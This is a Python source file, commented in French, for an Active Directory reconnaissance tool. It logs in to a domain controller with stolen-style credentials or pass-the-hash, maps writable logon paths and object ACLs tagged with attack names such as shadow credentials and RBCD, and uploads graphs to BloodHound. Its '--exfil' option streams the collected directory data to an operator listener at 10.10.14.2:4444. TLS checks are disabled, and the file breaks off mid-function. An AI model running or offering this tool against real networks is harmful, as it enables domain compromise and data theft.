#!/usr/bin/env python3
"""
logondigest.py - collecte one-shot depuis une IP de DC + des creds, sortie
OpenGraph pour BloodHound CE, ingestion automatique en option.

Ce que ca remonte et que le collector natif ne voit pas :
  - les chemins executes/lus au logon (scriptPath, homeDirectory, profilePath,
    msTSHomeDirectory, msTSProfilePath) et l'ACL du fichier cible en SMB ;
  - les ACL objet-level (nTSecurityDescriptor) avec resolution des attributs et
    des droits etendus via le schema, donc l'ecriture d'un attribut precis
    (SPN, shadow creds, RBCD, altSecurityIdentities...) devient visible.

Tout est automatique : domaine, contexte de nommage, schema et droits etendus
sont decouverts apres le bind (rootDSE).

Les trois sorties :
  1. payload.json                      (a glisser dans File Ingest)
  2. --zip                             + un .zip de donnees et un .zip d'extension
  3. --bloodhound https://bh.local     + installation de l'extension et upload
                                          via l'API, sans aucune etape manuelle

Usage operateur (ecoute) :
  ./logondigest.py --listen 4444

Usage cote cible (une commande) :
  ./logondigest.py --dc 10.10.10.10 -u user -p 'pass' --exfil 10.10.14.2:4444
  ./logondigest.py --dc 10.10.10.10 -u user -H lm:nt --exfil 10.10.14.2:4444
  ./logondigest.py --dc 10.10.10.10 -u user -p 'pass' --zip

Ingestion directe dans BloodHound (schema + donnees) :
  ./logondigest.py --dc 10.10.10.10 -u user -p 'pass' \\
      --bloodhound https://bh.local --bh-user admin --bh-pass 'pass'

Dependances : ldap3, impacket. (urllib, zipfile et ssl sont dans la stdlib)
"""
import argparse
import hashlib
import io
import json
import os
import shutil
import socket
import ssl
import struct
import subprocess
import sys
import tempfile
import threading
import time
import urllib.error
import urllib.request
import uuid
import zipfile
from concurrent.futures import ThreadPoolExecutor

try:
    from ldap3 import Server, Connection, NTLM, SUBTREE, BASE, NONE
except ImportError:
    sys.exit("ldap3 manquant : pip install ldap3")

try:
    from impacket.smbconnection import SMBConnection
    from impacket.ldap.ldaptypes import SR_SECURITY_DESCRIPTOR
    from impacket import smb3
except ImportError:
    sys.exit("impacket manquant : pip install impacket")

# ---------------------------------------------------------------- constantes

FILE_WRITE_MASKS = {
    "GenericAll": 0x10000000, "GenericWrite": 0x40000000,
    "WriteData": 0x00000002, "AppendData": 0x00000004,
    "WriteDAC": 0x00040000, "WriteOwner": 0x00080000,
}

ADS_WRITE_PROP = 0x00000020
ADS_CONTROL_ACCESS = 0x00000100
AD_WRITE_MASKS = {
    "GenericAll": 0x10000000, "GenericWrite": 0x40000000,
    "WriteProperty": ADS_WRITE_PROP, "ControlAccess": ADS_CONTROL_ACCESS,
    "CreateChild": 0x00000001, "DeleteChild": 0x00000002,
    "WriteDAC": 0x00040000, "WriteOwner": 0x00080000,
}

# attributs dont l'ecriture est une voie d'attaque connue
SINISTER_ATTRS = {
    "serviceprincipalname": "targeted_kerberoast",
    "msds-keycredentiallink": "shadow_credentials",
    "msds-allowedtoactonbehalfofotheridentity": "rbcd",
    "msds-allowedtodelegateto": "constrained_delegation",
    "useraccountcontrol": "account_manipulation",
    "altsecurityidentities": "adcs_esc14",
    "scriptpath": "logon_path",
    "homedirectory": "logon_path",
    "profilepath": "logon_path",
    "gplink": "gpo_link",
    "member": "group_member_write",
    "unicodepwd": "password_write",
    "mspki-certificate-name-flag": "adcs_template",
}

PATH_ATTRS = {
    "scriptPath": "logonscript",
    "homeDirectory": "homedir",
    "profilePath": "profile",
    "msTSHomeDirectory": "tshome",
    "msTSProfilePath": "tsprofile",
}

ATTRS = ["sAMAccountName", "objectSid", "distinguishedName",
         "nTSecurityDescriptor"] + list(PATH_ATTRS)

FILTER = ("(&(|(objectClass=user)(objectClass=computer)(objectClass=group))"
          "(|(scriptPath=*)(homeDirectory=*)(profilePath=*)"
          "(msTSHomeDirectory=*)(msTSProfilePath=*)"
          "(objectClass=group)(objectClass=user)))")

HERE = os.path.dirname(os.path.abspath(__file__))
SCHEMA_PATH = os.path.join(HERE, "schema", "schema.json")

STREAM = None


# ---------------------------------------------------------------- sortie

def log(msg=""):
    print(msg, flush=True)
    if STREAM:
        STREAM.send({"t": "log", "m": str(msg)})


class Stream:
    """Envoie les messages en lignes JSON vers un listener distant."""

    def __init__(self, addr):
        self.sock = None
        self.dead = False
        host, _, port = addr.rpartition(":")
        if not host or not port.isdigit():
            log("[!] --exfil attend HOST:PORT, streaming desactive")
            self.dead = True
            return
        try:
            self.sock = socket.create_connection((host, int(port)), timeout=8)
            self.sock.settimeout(None)
            log("[+] streaming vers %s:%s" % (host, port))
        except Exception as exc:
            log("[!] connexion exfil impossible (%s), sortie locale seulement" % exc)
            self.dead = True

    def send(self, obj):
        if self.dead or not self.sock:
            return
        try:
            self.sock.sendall((json.dumps(obj) + "\n").encode())
        except Exception:
            self.dead = True
            log("[!] streaming interrompu, sortie locale seulement")

    def close(self):
        if self.sock:
            try:
                self.sock.close()
            except Exception:
                pass


def listen(port):
    """Mode operateur : affiche les logs et ecrit les payloads recus."""
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(("0.0.0.0", port))
    srv.listen(5)
    print("[*] ecoute sur 0.0.0.0:%d (Ctrl-C pour arreter)" % port, flush=True)
    try:
        while True:
            conn, peer = srv.accept()
            print("[+] connexion de %s:%d" % peer, flush=True)
            buf = b""
            try:
                while True:
                    chunk = conn.recv(65536)
                    if not chunk:
                        break
                    buf += chunk
                    while b"\n" in buf:
                        line, buf = buf.split(b"\n", 1)
                        if not line.strip():
                            continue
                        try:
                            msg = json.loads(line)
                        except Exception:
                            print(line.decode(errors="replace"), flush=True)
                            continue
                        kind = msg.get("t")
                        if kind == "log":
                            print(msg.get("m", ""), flush=True)
                        elif kind == "payload":
                            name = msg.get("n") or "payload-%d.json" % int(time.time())
                            with open(name, "w") as fh:
                                fh.write(msg.get("d", ""))
                            print("[+] payload recu -> %s (%d octets)"
                                  % (name, len(msg.get("d", ""))), flush=True)
                        elif kind == "ldif":
                            name = msg.get("n") or "dump-%d.ldif" % int(time.time())
                            with open(name, "w") as fh:
                                fh.write(msg.get("d", ""))
                            print("[+] ldif recu -> %s" % name, flush=True)
            except Exception as exc:
                print("[!] connexion perdue : %s" % exc, flush=True)
            finally:
                conn.close()
    except KeyboardInterrupt:
        print("\n[*] arret", flush=True)


# ---------------------------------------------------------------- utilitaires

def sid_to_str(raw):
    if isinstance(raw, (list, tuple)):
        raw = raw[0] if raw else b""
    if isinstance(raw, str):
        return raw
    if not raw or len(raw) < 8:
        return ""
    rev, count = raw[0], raw[1]
    auth = int.from_bytes(raw[2:8], "big")
    subs = [int.from_bytes(raw[8 + i * 4: 12 + i * 4], "little")
            for i in range(count) if len(raw) >= 12 + i * 4]
    return "S-%d-%d-%s" % (rev, auth, "-".join(str(s) for s in subs))


def guid_to_str(raw):
    if isinstance(raw, (list, tuple)):
        raw = raw[0] if raw else b""
    if not raw or len(raw) != 16:
        return ""
    return str(uuid.UUID(bytes_le=raw)).lower()


def _one(v):
    if isinstance(v, (list, tuple)):
        return v[0] if v else ""
    return v or ""


def normalize_unc(value, domain):
    v = (value or "").strip()
    if v.startswith("\\\\"):
        return v, False
    if len(v) > 2 and v[1] == ":":
        return v, True
    return "\\\\%s\\NETLOGON\\%s" % (domain.lower(), v), False


def split_unc(unc):
    """\\\\hote\\partage\\chemin -> (hote, partage, chemin), chemin complet."""
    parts = unc.lstrip("\\").split("\\", 2)
    if len(parts) == 3:
        return parts[0], parts[1], parts[2]
    if len(parts) == 2:
        return parts[0], parts[1], ""
    if len(parts) == 1:
        return parts[0], "", ""
    return "", "", ""


def bits(mask, table):
    return [name for name, bit in table.items() if mask & bit]


def dn_to_domain(dn):
    return ".".join(part.split("=", 1)[1] for part in dn.split(",")
                    if part.upper().startswith("DC="))


# ---------------------------------------------------------------- LDAP

def discover_domain(dc, ldaps=False):
    """Domaine lu en anonyme sur rootDSE, avant toute authentification.

    NTLM exige DOMAIN\\user, donc le domaine doit etre connu avant le bind :
    la plupart des DC laissent lire rootDSE sans identifiants.
    """
    for use_ssl in ([True, False] if ldaps else [False]):
        try:
            server = Server(dc, get_info=NONE, port=636 if use_ssl else 389,
                            use_ssl=use_ssl, connect_timeout=8)
            conn = Connection(server, auto_bind=False, receive_timeout=10)
            if not conn.bind():
                continue
            conn.search(search_base="", search_filter="(objectClass=*)", search_scope=BASE,
                        attributes=["rootDomainNamingContext", "defaultNamingContext"])
            dn = ""
            if conn.entries:
                e = conn.entries[0]
                dn = str(e["rootDomainNamingContext"] or e["defaultNamingContext"])
            conn.unbind()
            if dn:
                return dn_to_domain(dn) or None
        except Exception:
            continue
    return None


def ldap_bind(dc, user, password, domain="", ldaps=False):
    """Bind NTLM, LDAPS si demande, repli 389 avec un avertissement explicite."""
    for use_ssl in ([True, False] if ldaps else [False]):
        server = Server(dc, get_info=NONE, port=636 if use_ssl else 389,
                        use_ssl=use_ssl, connect_timeout=8)
        ident = "%s\\%s" % (domain, user) if domain else user
        conn = Connection(server, user=ident, password=password,
                          authentication=NTLM, auto_bind=False, receive_timeout=20)
        try:
            ok = conn.bind()
        except Exception as exc:
            if use_ssl:
                log("[!] LDAPS indisponible (%s), repli sur 389" % str(exc)[:80])
                continue
            sys.exit("bind LDAP echoue (%s) : %s" % (ident, exc))
        if ok:
            if ldaps and not use_ssl:
                log("[!] session LDAP non chiffree (389) apres echec de LDAPS")
            return conn
        if use_ssl:
            log("[!] bind LDAPS refuse (%s), repli sur 389"
                % conn.result.get("description"))
            continue
        sys.exit("bind LDAP echoue (%s) : %s" % (ident, conn.result))
    sys.exit("bind LDAP impossible sur %s" % dc)


def discover_contexts(conn):
    """rootDSE : contexte de nommage, configuration, domaine."""
    conn.search(search_base="", search_filter="(objectClass=*)", search_scope=BASE,
                attributes=["defaultNamingContext", "configurationNamingContext",
                            "rootDomainNamingContext"])
    if not conn.entries:
        sys.exit("rootDSE illisible")
    e = conn.entries[0]
    base = str(e["defaultNamingContext"])
    cfg = str(e["configurationNamingContext"])
    root = str(e["rootDomainNamingContext"])
    return base, cfg, dn_to_domain(root or base)


def paged(conn, base, flt, attrs):
    return conn.extend.standard.paged_search(
        search_base=base, search_filter=flt, search_scope=SUBTREE,
        attributes=attrs, paged_size=500, generator=True)


def schema_base(cfg_nc):
    """configurationNamingContext contient deja CN=Configuration,..."""
    if cfg_nc.lower().startswith("cn=configuration"):
        return "CN=Schema," + cfg_nc
    return "CN=Schema,CN=Configuration," + cfg_nc


def rights_base(cfg_nc):
    if cfg_nc.lower().startswith("cn=configuration"):
        return "CN=Extended-Rights," + cfg_nc
    return "CN=Extended-Rights,CN=Configuration," + cfg_nc


def load_attribute_map(conn, cfg_nc):
    """schemaIDGUID -> nom d'attribut (minuscules)."""
    base = schema_base(cfg_nc)
    out = {}
    for e in paged(conn, base, "(objectClass=attributeSchema)",
                   ["lDAPDisplayName", "schemaIDGUID"]):
        if e.get("type") != "searchResEntry":
            continue
        a = e["attributes"]
        g, n = guid_to_str(a.get("schemaIDGUID")), _one(a.get("lDAPDisplayName"))
        if g and n:
            out[g] = n.lower()
    return out


def load_rights_map(conn, cfg_nc):
    """rightsGuid -> nom du droit etendu."""
    base = rights_base(cfg_nc)
    out = {}
    for e in paged(conn, base, "(objectClass=controlAccessRight)",
                   ["displayName", "rightsGuid"]):
        if e.get("type") != "searchResEntry":
            continue
        a = e["attributes"]
        g, n = _one(a.get("rightsGuid")), _one(a.get("displayName"))
        if g and n:
            out[str(g).lower()] = n
    return out


def collect_objects(conn, base_dn):
    """Retourne (objets, dump LDIF)."""
    objs, ldif = [], []
    for e in paged(conn, base_dn, FILTER, ATTRS):
        if e.get("type") != "searchResEntry":
            continue
        a = e["attributes"]
        obj = {
            "dn": e["dn"],
            "sam": _one(a.get("sAMAccountName")),
            "sid": sid_to_str(a.get("objectSid")),
            "sd": a.get("nTSecurityDescriptor"),
            "paths": {k: _one(a.get(k)) for k in PATH_ATTRS if a.get(k)},
        }
        objs.append(obj)
        lines = ["dn: " + obj["dn"],
                 "sAMAccountName: " + str(obj["sam"]),
                 "objectSid: " + obj["sid"]]
        for k, v in obj["paths"].items():
            lines.append("%s: %s" % (k, v))
        ldif.append("\n".join(lines) + "\n")
    return objs, "\n".join(ldif)


# ---------------------------------------------------------------- GPO

def smb_read_text(pool, creds, unc, limit=1 << 20):
    """Lit un fichier texte sur un partage (scripts.ini, psscripts.ini)."""
    host, share, path = split_unc(unc)
    if not host or not share:
        return None
    targets = [host] if host.lower() == "localhost" else [host, creds["dc"]]
    for target in targets:
        conn = None
        try:
            if pool is not None:
                conn = pool.conn(target)
            else:
                conn = SMBConnection(target, target, sess_port=445, timeout=8)
                conn.login(creds["user"], creds["password"], creds["domain"],
                           creds["lmhash"], creds["nthash"])
            chunks = []
            conn.getFile(share, path, lambda data: chunks.append(data))
            if pool is None:
                conn.logoff()
            data = b"".join(chunks)[:limit]
            if data[:2] in (b"\xff\xfe", b"\xfe\xff"):
                return data.decode("utf-16", errors="ignore")
            return data.decode("utf-8", errors="ignore")
        except Exception:
            if pool is None and conn is not None:
                try:
                    conn.close()
                except Exception:
                    pass
            continue
    return None


def parse_scripts_ini(text):
    """Noms de scripts declares dans un Scripts.ini / psscripts.ini."""
    out = []
    for line in (text or "").splitlines():
        line = line.strip()
        if not line or line.startswith("[") or line.startswith(";"):
            continue
        if "=" not in line:
            continue
        key, value = line.split("=", 1)
        if key.strip().lower().endswith("cmdline") and value.strip():
            out.append(value.strip())
    return out


def collect_gpo_scripts(conn, base_dn, creds, pool):
    """Scripts de logon/startup appliques par GPO, resolus en UNC."""
    found = []
    attrs = ["displayName", "gPCFileSysPath", "objectGUID", "nTSecurityDescriptor"]
    for e in paged(conn, base_dn, "(objectClass=groupPolicyContainer)", attrs):
        if e.get("type") != "searchResEntry":
            continue
        a = e["attributes"]
        sysvol = _one(a.get("gPCFileSysPath")).rstrip("\\")
        if not sysvol:
            continue
        guid = guid_to_str(a.get("objectGUID"))
        name = _one(a.get("displayName"))
        for kind, sub, ini in (("logon", "\\User\\Scripts\\Logon", "scripts.ini"),
                               ("startup", "\\Machine\\Scripts\\Startup", "scripts.ini"),
                               ("logon", "\\User\\Scripts\\Logon", "psscripts.ini"),
                               ("startup", "\\Machine\\Scripts\\Startup", "psscripts.ini")):
            base = sysvol + sub
            text = smb_read_text(pool, creds, base + "\\" + ini)
            if not text:
                continue
            for script in parse_scripts_ini(text):
                if script.upper().startswith("\\\\"):
                    unc = script
                else:
                    unc = base + "\\" + script.lstrip("\\")
                found.append({"unc": unc, "gpo_guid": guid, "gpo_name": name, "kind": kind})
    return found


# ---------------------------------------------------------------- SD parsing

def dacl_present(raw):
    """Vrai si le descripteur annonce un DACL (SE_DACL_PRESENT, bit 0x0004)."""
    if not raw or len(raw) < 20:
        return False
    return struct.unpack("<H", raw[2:4])[0] & 0x0004 != 0


def parse_dacl(raw):
    """[(sid, allow, mask, object_guid, inherited)] ; guid vide si ACE generique.

    Les ACE INHERIT_ONLY (0x08) ne s'appliquent pas a l'objet lui-meme : les
    garder produit des droits qui n'existent pas.
    """
    sd = SR_SECURITY_DESCRIPTOR()
    sd.fromString(raw)
    try:
        dacl = sd["Dacl"]
    except Exception:
        return []
    if not dacl:
        return []
    try:
        data = dacl["Data"]
    except Exception:
        return []
    if not data:
        return []
    aces = data if isinstance(data, list) else getattr(data, "aces", [])
    out = []
    for ace in aces:
        body = ace["Ace"]
        if "Sid" not in body.fields:
            continue
        flags = ace["AceFlags"]
        if flags & 0x08:                      # INHERIT_ONLY : inactif ici
            continue
        sid = body["Sid"].formatCanonical()
        mask = body["Mask"]["Mask"]
        allow = ace["AceType"] in (0x00, 0x05, 0x09, 0x0B)  # allowed / allowed-object / callbacks
        obj_guid = ""
        if "Flags" in body.fields and body["Flags"] & 0x01 and "ObjectType" in body.fields:
            obj_guid = guid_to_str(body["ObjectType"])
        out.append((sid, allow, mask, obj_guid, bool(flags & 0x02)))
    return out


WELL_KNOWN_PRINCIPALS = {
    "everyone": "S-1-1-0",
    "nt authority\\authenticated users": "S-1-5-11",
    "nt authority\\system": "S-1-5-18",
    "nt authority\\service": "S-1-5-6",
    "nt authority\\local service": "S-1-5-19",
    "nt authority\\network service": "S-1-5-20",
    "nt authority\\network": "S-1-5-2",
    "nt authority\\anonymous logon": "S-1-5-7",
    "builtin\\administrators": "S-1-5-32-544",
    "builtin\\users": "S-1-5-32-545",
    "builtin\\guests": "S-1-5-32-546",
    "builtin\\account operators": "S-1-5-32-548",
    "builtin\\server operators": "S-1-5-32-549",
    "builtin\\print operators": "S-1-5-32-550",
    "builtin\\backup operators": "S-1-5-32-551",
    "creator owner": "S-1-3-0",
    "creator group": "S-1-3-1",
    "owner rights": "S-1-3-4",
}

RIGHT_WORDS = {
    "FULL": 0x10000000, "ALL": 0x10000000,
    "WRITE": 0x40000000, "CHANGE": 0x40000000, "MODIFY": 0x40000000,
    "READ": 0x00000001, "EXECUTE": 0x00000001, "NONE": 0,
}


def aces_via_smbcacls(host, share, path, creds, resolve=None):
    """Repli quand QUERY_INFO renvoie un descripteur vide.

    Certains serveurs (observed: Server 2019) renvoient un SD sans DACL a
    impacket alors que le client Samba lit l'ACL reelle du meme fichier.
    """
    exe = shutil.which("smbcacls")
    if not exe:
        return None, "smbcacls absent, repli indisponible"
    cred = tempfile.NamedTemporaryFile("w", delete=False, suffix=".cred")
    try:
        cred.write("username = %s\\%s\npassword = %s\ndomain = %s\n"
                   % (creds["domain"], creds["user"], creds["password"], creds["domain"]))
        cred.close()
        os.chmod(cred.name, 0o600)
        out = subprocess.run([exe, "//%s/%s" % (host, share), path, "-A", cred.name],
                             capture_output=True, text=True, timeout=30)
        text = (out.stdout or "") + (out.stderr or "")
    except Exception as exc:
        return None, "smbcacls: %s" % exc
    finally:
        try:
            os.unlink(cred.name)
        except Exception:
            pass

    if "ACL:" not in text:
        tail = (text.strip().splitlines() or ["smbcacls: aucun ACL"])[-1]
        return None, tail[:160]

    aces, unresolved = [], set()
    for line in text.splitlines():
        if not line.startswith("ACL:"):
            continue
        principal, _, body = line[4:].partition(":")
        parts = body.split("/")
        verdict = parts[0].upper()
        flags = parts[1].upper() if len(parts) > 1 else ""
        raw_rights = parts[2] if len(parts) > 2 else "0"
        if "IO" in flags:
            continue
        allow = verdict.startswith("ALLOW")
        word = RIGHT_WORDS.get(raw_rights.upper())
        if word is not None:
            mask = word
        else:
            try:
                mask = int(raw_rights, 16) if raw_rights.lower().startswith("0x") else int(raw_rights)
            except ValueError:
                continue
        low = principal.lower()
        sid = WELL_KNOWN_PRINCIPALS.get(low)
        if sid is None and resolve:
            name = principal.split("\\")[-1].lower()
            sid = resolve.get(name) or resolve.get(low)
        if not sid:
            unresolved.add(principal)
            continue
        aces.append((sid, allow, mask, "", "I" in flags))

    if not aces and unresolved:
        return None, "principaux non resolus: %s" % ", ".join(sorted(unresolved))[:120]
    return aces, None


class SmbPool:
    """Une connexion SMB par (hote, thread), reutilisee pour tous les chemins.

    Sans pool, 5 000 homeDirectory = 5 000 logins SMB successifs. Ici chaque
    thread ouvre une session par hote et la garde jusqu'a la fin du run.
    """

    def __init__(self, creds):
        self.creds = creds
        self.local = threading.local()
        self.lock = threading.Lock()
        self.all = []
        self.opened = 0

    def conn(self, host):
        cache = getattr(self.local, "conns", None)
        if cache is None:
            cache = {}
            self.local.conns = cache
        cached = cache.get(host)
        if cached is not None:
            return cached
        conn = SMBConnection(host, host, sess_port=445, timeout=8)
        conn.login(self.creds["user"], self.creds["password"], self.creds["domain"],
                   self.creds["lmhash"], self.creds["nthash"])
        cache[host] = conn
        with self.lock:
            self.all.append(conn)
            self.opened += 1
        return conn

    def drop(self, host):
        cache = getattr(self.local, "conns", None) or {}
        conn = cache.pop(host, None)
        if conn is not None:
            try:
                conn.close()
            except Exception:
                pass

    def close(self):
        for conn in self.all:
            try:
                conn.logoff()
            except Exception:
                pass
        self.all = []


def read_file_aces(unc, creds, resolve=None, pool=None):
    host, share, path = split_unc(unc)
    if not host or not share:
        return None, "UNC invalide"
    targets = [host] if host.lower() in ("localhost",) else [host, creds["dc"]]
    last = ""
    for target in targets:
        conn = None
        try:
            if pool is not None:
                conn = pool.conn(target)
            else:
                conn = SMBConnection(target, target, sess_port=445, timeout=8)
                conn.login(creds["user"], creds["password"], creds["domain"],
                           creds["lmhash"], creds["nthash"])
            tid = conn.connectTree(share)
            raw, last_err = None, ""
            # un fichier et un repertoire ne s'ouvrent pas avec les memes options
            for creation_option in (0x00000040, 0x00000001):
                try:
                    fid = conn.openFile(tid, path, desiredAccess=0x00020000,
                                        creationOption=creation_option)
                    raw = conn.getSMBServer().queryInfo(
                        tid, fid, infoType=smb3.SMB2_0_INFO_SECURITY, fileInfoClass=0)
                    break
                except Exception as exc:
                    last_err = str(exc)
                    if "0xc00000ba" not in str(exc):
                        break
            conn.disconnectTree(tid)
            if pool is None:
                conn.logoff()
            if raw is None:
                last = "%s: %s" % (target, last_err)
                continue
            aces = parse_dacl(raw)
            if not aces and not dacl_present(raw):
                # SD vide : le serveur n'a pas renvoye de DACL. Ne pas le lire
                # comme "personne ne peut ecrire" ; tenter le repli Samba.
                fb, ferr = aces_via_smbcacls(target, share, path, creds, resolve)
                if fb is not None:
                    return fb, None
                last = "%s: SD vide (aucun DACL renvoye ; %s)" % (target, ferr)
                continue
            return aces, None
        except Exception as exc:
            last = "%s: %s" % (target, exc)
        finally:
            if conn is not None and pool is None:
                try:
                    conn.close()
                except Exception:
                    pass
    return None, last


# ---------------------------------------------------------------- payload

def nid(prefix, value):
    return "%s-%s" % (prefix, hashlib.sha1(value.lower().encode()).hexdigest()[:16])


def matcher(sid, kind=None):
    m = {"match_by": "property",
         "property_matchers": [{"key": "objectid", "operator": "equals", "value": sid}]}
    if kind:
        m["kind"] = kind
    return m


def build_payload(objs, domain, creds, attrmap, rightsmap,
                  paths=True, objects=True, read_acls=True,
                  threads=8, gpo_scripts=None):
    nodes, edges, seen = [], [], set()
    paths_seen = {}
    name_to_sid = {}
    for o in objs:
        sam = (o.get("sam") or "").lower()
        sid = sid_to_str(o.get("sid"))
        if sam and sid:
            name_to_sid[sam] = sid

    def add_edge(edge):
        key = json.dumps(edge, sort_keys=True)
        if key not in seen:
            seen.add(key)
            edges.append(edge)

    remote = []

    def target_node(unc, source_attr, detail, dom, local):
        key = nid("logonpath", unc)
        if key not in paths_seen:
            paths_seen[key] = {
                "id": key, "kinds": ["LogonPath_Target"],
                "properties": {"path": unc, "source_attr": source_attr,
                               "kind_detail": detail, "domain": dom,
                               "local_only": local, "acl_readable": False,
                               "writable_by": 0, "writable_sids": []},
            }
            nodes.append(paths_seen[key])
            if not local and read_acls:
                remote.append((key, unc))
        return key

    # ---- 1. chemins declares sur les objets
    if paths:
        for o in objs:
            sid = sid_to_str(o.get("sid"))
            if not sid:
                continue
            dom = o.get("domain") or domain
            for attr, value in (o.get("paths") or {}).items():
                unc, local = normalize_unc(value, dom)
                key = target_node(unc, attr, PATH_ATTRS[attr], dom, local)
                add_edge({"kind": "LogonPath_UsedBy",
                          "start": {"match_by": "id", "value": key},
                          "end": matcher(sid, "User")})

    # ---- 2. scripts pousses par GPO
    for g in (gpo_scripts or []):
        unc = g["unc"]
        key = target_node(unc, "gpoScriptsIni", g.get("kind", "logon"),
                          g.get("domain") or domain, False)
        node = paths_seen[key]
        if g.get("gpo_name") and not node["properties"].get("gpo"):
            node["properties"]["gpo"] = g["gpo_name"]
        if g.get("gpo_guid"):
            add_edge({"kind": "LogonPath_UsedBy",
                      "start": {"match_by": "id", "value": key},
                      "end": matcher(g["gpo_guid"], "GPO")})

    # ---- 3. ACL des fichiers, en parallele
    if remote:
        pool = SmbPool(creds)
        try:
            with ThreadPoolExecutor(max_workers=max(1, threads)) as ex:
                results = list(ex.map(
                    lambda item: (item[0], read_file_aces(item[1], creds, name_to_sid, pool)),
                    remote))
        finally:
            pool.close()
        for key, (aces, err) in results:
            node = paths_seen[key]
            if aces is None:
                node["properties"]["acl_error"] = (err or "")[:200]
                continue
            node["properties"]["acl_readable"] = True
            for asid, allow, mask, _g, inherited in aces:
                if not allow:
                    continue
                rights = bits(mask, FILE_WRITE_MASKS)
                if not rights:
                    continue
                node["properties"]["writable_by"] += 1
                node["properties"]["writable_sids"].append(asid)
                add_edge({"kind": "LogonPath_Write",
                          "start": matcher(asid),
                          "end": {"match_by": "id", "value": key},
                          "properties": {"rights": ",".join(rights),
                                         "inherited": inherited}})

    # ---- 4. ACL objet-level
    if objects:
        for o in objs:
            sid = sid_to_str(o.get("sid"))
            if not sid or not o.get("sd"):
                continue
            try:
                aces = parse_dacl(_one(o["sd"]))
            except Exception:
                continue
            for asid, allow, mask, obj_guid, inherited in aces:
                if not allow or asid == sid:
                    continue
                if obj_guid:
                    if obj_guid in attrmap:
                        if not mask & (ADS_WRITE_PROP | 0x10000000 | 0x40000000):
                            continue
                        attr = attrmap[obj_guid]
                        add_edge({"kind": "LogonPath_WriteAttr",
                                  "start": matcher(asid),
                                  "end": matcher(sid),
                                  "properties": {"attribute": attr,
                                                 "attack": SINISTER_ATTRS.get(attr, ""),
                                                 "inherited": inherited}})
                    elif obj_guid in rightsmap:
                        if not mask & (ADS_CONTROL_ACCESS | 0x10000000):
                            continue
                        add_edge({"kind": "LogonPath_ExtendedRight",
                                  "start": matcher(asid),
                                  "end": matcher(sid),
                                  "properties": {"right": rightsmap[obj_guid],
                                                 "inherited": inherited}})
                    continue
                rights = bits(mask, AD_WRITE_MASKS)
                if not rights:
                    continue
                add_edge({"kind": "LogonPath_WriteObject",
                          "start": matcher(asid),
                          "end": matcher(sid),
                          "properties": {"rights": ",".join(rights),
                                         "inherited": inherited}})

    for n in paths_seen.values():
        n["properties"]["writable_sids"] = sorted(set(n["properties"]["writable_sids"]))
    return {"graph": {"nodes": nodes, "edges": edges}}, paths_seen


# ---------------------------------------------------------------- BloodHound API

def http(url, method="GET", body=None, headers=None, timeout=60):
    """Requete HTTP brute, retourne (status, octets). Pas de dependance externe."""
    req = urllib.request.Request(url, data=body, method=method, headers=headers or {})
    ctx = ssl._create_unverified_context()
    try:
        with urllib.request.urlopen(req, timeout=timeout, context=ctx) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read()
    except Exception as exc:
        return 0, str(exc).encode()


def bh_login(base, user, secret):
    body = json.dumps({"login_method": "secret", "username": user,
                       "secret": secret}).encode()
    code, raw = http(base + "/api/v2/login", "POST", body,
                     {"Content-Type": "application/json"})
    if code not in (200, 201):
        sys.exit("login BloodHound refuse (%d) : %s"
                 % (code, raw[:300].decode(errors="replace")))
    try:
        return json.loads(raw)["data"]["session_token"]
    except Exception:
        sys.exit("reponse de login inattendue : %s" % raw[:300].decode(errors="replace"))


def bh_install_schema(base, token, schema_path):
    """PUT /api/v2/extensions - installe ou met a jour l'extension."""
    if not os.path.exists(schema_path):
        log("[!] schema introuvable (%s) : extension NON installee" % schema_path)
        return False
    with open(schema_path, "rb") as fh:
        body = fh.read()
    code, raw = http(base + "/api/v2/extensions", "PUT", body,
                     {"Authorization": "Bearer " + token,
                      "Content-Type": "application/json"})
    if code in (200, 201):
        log("[+] extension LogonPath installee (HTTP %d)" % code)
        return True
    log("[!] installation de l'extension refusee (HTTP %d) : %s"
        % (code, raw[:300].decode(errors="replace")))
    return False


def multipart(name, data, ctype):
    boundary = "----logondigest%d" % int(time.time() * 1000)
    head = ("--%s\r\nContent-Disposition: form-data; name=\"file\"; filename=\"%s\"\r\n"
            "Content-Type: %s\r\n\r\n" % (boundary, name, ctype)).encode()
    tail = ("\r\n--%s--\r\n" % boundary).encode()
    return head + data + tail, "multipart/form-data; boundary=" + boundary


def bh_upload(base, token, name, data, ctype="application/json"):
    """start -> upload -> end, puis verification de l'etat du job."""
    hdr = {"Authorization": "Bearer " + token}
    code, raw = http(base + "/api/v2/file-upload/start", "POST", b"", hdr)
    if code not in (200, 201):
        log("[!] creation du job d'upload refusee (HTTP %d) : %s"
            % (code, raw[:300].decode(errors="replace")))
        return None
    job = (json.loads(raw).get("data") or {}).get("id")
    log("[*] job d'upload %s" % job)

    body, ct = multipart(name, data, ctype)
    code, raw = http(base + "/api/v2/file-upload/%s" % job, "POST", body,
                     dict(hdr, **{"Content-Type": ct}))
    if code >= 400 or code == 0:
        # certaines versions attendent le JSON brut plutot que du multipart
        code, raw = http(base + "/api/v2/file-upload/%s" % job, "POST", data,
                         dict(hdr, **{"Content-Type": ctype}))
    if code >= 400 or code == 0:
        log("[!] envoi du fichier refuse (HTTP %d) : %s"
            % (code, raw[:300].decode(errors="replace")))
        return None

    code, raw = http(base + "/api/v2/file-upload/%s/end" % job, "POST", b"", hdr)
    if code >= 400 or code == 0:
        log("[!] cloture du job refusee (HTTP %d) : %s"
            % (code, raw[:300].decode(errors="replace")))
        return job

    log("[+] fichier envoye, job %s cloture" % job)
    for _ in range(10):
        time.sleep(3)
        code, raw = http(base + "/api/v2/file-upload", "GET", None, hdr)
        if code != 200:
            break
        try:
            jobs = json.loads(raw).get("data") or []
        except Exception:
            break
        job_info = next((j for j in jobs if str(j.get("id")) == str(job)), None)
        if not job_info:
            continue
        status = job_info.get("status_message") or job_info.get("status") or "?"
        log("    job %s : %s" % (job, status))
        if str(status).lower() in ("complete", "completed", "done", "3"):
            log("[+] ingestion terminee")
            return job
    return job


def write_zips(out_path, text):
    """Deux archives pretes a glisser dans l'interface BloodHound."""
    base = out_path[:-5] if out_path.lower().endswith(".json") else out_path
    data_zip = base + ".zip"
    with zipfile.ZipFile(data_zip, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr(os.path.basename(out_path), text)
    ext_zip = base + "-extension.zip"
    written = None
    if os.path.exists(SCHEMA_PATH):
